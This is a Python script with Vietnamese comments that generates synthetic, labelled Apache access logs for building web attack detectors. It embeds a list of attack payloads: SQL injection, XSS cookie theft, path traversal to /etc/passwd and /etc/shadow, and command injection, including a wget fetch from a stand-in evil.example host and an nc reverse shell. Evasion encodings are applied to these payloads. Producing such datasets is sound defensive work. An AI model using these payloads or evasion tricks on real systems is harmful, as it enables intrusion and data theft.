"""Sinh nhật ký truy cập HTTP tổng hợp, có nhãn, theo Combined Log Format của Apache.

Mỗi dòng log đi kèm nhãn: 'normal' hoặc tên nhóm tấn công, cùng biến thể mã hóa.
Payload tấn công được tạo từ khuôn mẫu theo nhóm (sqli, xss, traversal, cmdi,
scanner, sensitive) và được biến đổi theo các kiểu: nguyên bản, mã hóa URL,
mã hóa URL kép, chữ hoa thường lẫn lộn, chèn chú thích SQL, khoảng trắng bất thường.
Truy cập bình thường có chủ ý chứa một số từ dễ gây báo động nhầm (select, union, ...).
"""
import argparse, csv, random
from datetime import datetime, timedelta
from urllib.parse import quote

PATHS = ["/", "/index.php", "/products", "/product/view", "/search", "/cart", "/cart/add",
         "/checkout", "/account/login", "/account/profile", "/blog", "/blog/post", "/contact",
         "/api/v1/items", "/api/v1/orders", "/static/css/main.css", "/static/js/app.js",
         "/images/banner.jpg", "/favicon.ico", "/robots.txt", "/sitemap.xml"]
WORDS = ["laptop", "phone", "headphones", "coffee", "tea", "book", "shoes", "jacket", "lamp",
         "desk", "chair", "camera", "watch", "bag", "flower", "garden", "kitchen", "toy"]
# Từ khóa hợp lệ nhưng dễ gây báo động nhầm; xuất hiện với xác suất BAIT_PROB mỗi tham số.
BAIT_WORDS = ["select size", "union jack flag", "hydrangea", "drop shipping", "script writing book",
              "onload adapter", "alert bell", "sleep(mask) set", "cat food", "ls cable"]
BAIT_PROB = 0.02
UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
       "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
       "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
       "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
       "curl/8.4.0", "python-requests/2.31.0", "Googlebot/2.1 (+http://www.google.com/bot.html)"]

ATTACKS = {
    "sqli": ["1' OR '1'='1", "1' OR 1=1-- -", "1 UNION SELECT username,password FROM users",
             "1 UNION ALL SELECT NULL,@@version", "1' AND SLEEP(5)-- -", "1;WAITFOR DELAY '0:0:5'--",
             "1 AND extractvalue(1,concat(0x7e,version()))", "admin'--",
             "1 UNION SELECT table_name FROM information_schema.tables", "1' AND 1=2 UNION SELECT 1,2-- -",
             "1; DROP TABLE users", "1' ORDER BY 1-- -", "1 AND updatexml(1,concat(0x7e,user()),1)"],
    "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>",
            "<svg onload=alert(1)>", "javascript:alert(1)", "<iframe src=javascript:alert(1)>",
            "<body onload=prompt(1)>", "\"><script>eval(String.fromCharCode(97,108))</script>",
            "<a onmouseover=alert(1)>x</a>"],
    "traversal": ["../../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "....//....//etc/passwd",
                  "/etc/shadow", "php://filter/convert.base64-encode/resource=index.php",
                  "file:///etc/passwd", "../../../../proc/self/environ", "php://input"],
    "cmdi": ["127.0.0.1; cat /etc/passwd", "127.0.0.1|id", "127.0.0.1 && whoami", "$(id)", "`id`",
             "x; wget http://evil.example/sh -O /tmp/s", "x; /bin/bash -i", "x|nc -e /bin/sh 10.0.0.1 4444",
             "x; uname -a"],
    "sensitive": ["/.env", "/.git/config", "/wp-config.php", "/phpmyadmin/index.php", "/server-status",
                  "/.htaccess", "/backup.sql", "/config.php.bak", "/actuator/env", "/.ssh/id_rsa"],
    "scanner": ["sqlmap/1.7.2#stable (https://sqlmap.org)", "Mozilla/5.00 (Nikto/2.5.0)",
                "Nmap Scripting Engine", "masscan/1.3", "gobuster/3.6", "WPScan v3.8.25",
                "zgrab/0.x", "Mozilla/5.0 (compatible; Nessus)"],
}
PARAMS = ["id", "q", "page", "cat", "file", "host", "redirect", "name"]


def mixed_case(s, rng):
    return "".join(c.upper() if rng.random() < 0.5 else c.lower() for c in s)


def sql_comment(s, rng):
    # chèn chú thích /**/ vào giữa từ khóa: UN/**/ION SEL/**/ECT -> không còn khớp chính xác
    for kw in ["UNION", "SELECT", "SLEEP", "OR", "AND", "ORDER"]:
        if kw in s.upper():
            i = s.upper().index(kw)
            cut = max(1, len(kw) // 2)
            s = s[:i + cut] + "/**/" + s[i + cut:]
    return s


def odd_space(s, rng):
    return s.replace(" ", rng.choice(["\t", "  ", "%09", "+"]))


VARIANTS = ["plain", "urlenc", "double_urlenc", "mixed_case", "odd_space", "sql_comment"]
VARIANT_WEIGHTS = [0.40, 0.20, 0.10, 0.15, 0.10, 0.05]


def apply_variant(payload, variant, rng):
    if variant == "plain":
        return quote(payload, safe="/:=&?.,()'@*<>\"!;|$`\\ ").replace(" ", "+")
    if variant == "urlenc":
        return quote(payload, safe="")
    if variant == "double_urlenc":
        return quote(quote(payload, safe=""), safe="")
    if variant == "mixed_case":
        return quote(mixed_case(payload, rng), safe="/:=&?.,()'@*<>\"!;|$`\\ ").replace(" ", "+")
    if variant == "odd_space":
        return odd_space(payload, rng)
    if variant == "sql_comment":
        return quote(sql_comment(payload, rng), safe="/:=&?.,()'@*<>\"!;|$`\\ ").replace(" ", "+")
    raise ValueError(variant)


def pick_word(rng):
    return rng.choice(BAIT_WORDS) if rng.random() < BAIT_PROB else rng.choice(WORDS)


def gen_line(rng, t, attack_ratio):
    ip = f"{rng.randint(1, 223)}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"
    ua = rng.choice(UAS)
    path = rng.choice(PATHS)
    label, variant = "normal", "-"
    query = ""
    if rng.random() < 0.6:
        query = "?" + "&".join(f"{rng.choice(PARAMS[:4])}={quote(pick_word(rng)).replace('%20', '+')}"
                               for _ in range(rng.randint(1, 2)))
    if rng.random() < attack_ratio:
        label = rng.choice(list(ATTACKS))
        payload = rng.choice(ATTACKS[label])
        if label == "scanner":
            ua = payload
        elif label == "sensitive":
            path, query = payload, ""
        else:
            variant = rng.choices(VARIANTS, VARIANT_WEIGHTS)[0]
            if label != "sqli" and variant == "sql_comment":
                variant = "plain"
            query = f"?{rng.choice(PARAMS)}={apply_variant(payload, variant, rng)}"
    method = "POST" if path in ("/cart/add", "/account/login", "/checkout") else "GET"
    status = rng.choices([200, 302, 404, 403, 500], [0.80, 0.05, 0.10, 0.03, 0.02])[0]
    size = rng.randint(200, 50000)
    ts = t.strftime("%d/%b/%Y:%H:%M:%S +0700")
    line = f'{ip} - - [{ts}] "{method} {path}{query} HTTP/1.1" {status} {size} "-" "{ua}"'
    return line, label, variant


def generate(n_lines, attack_ratio=0.05, seed=2026):
    rng = random.Random(seed)
    t = datetime(2026, 11, 1, 0, 0, 0)
    rows = []
    for _ in range(n_lines):
        t += timedelta(seconds=rng.randint(0, 3))
        rows.append(gen_line(rng, t, attack_ratio))
    return rows


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--lines", type=int, default=50000)
    ap.add_argument("--attack-ratio", type=float, default=0.05)
    ap.add_argument("--seed", type=int, default=2026)
    ap.add_argument("--out", default="data/http_access_labeled")
    a = ap.parse_args()
    rows = generate(a.lines, a.attack_ratio, a.seed)
    with open(a.out + ".log", "w", encoding="utf-8") as f:
        for line, _, _ in rows:
            f.write(line + "\n")
    with open(a.out + "_labels.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["line_no", "label", "variant"])
        for i, (_, lab, var) in enumerate(rows, 1):
            w.writerow([i, lab, var])
    print(f"Đã sinh {len(rows)} dòng -> {a.out}.log")


if __name__ == "__main__":
    main()
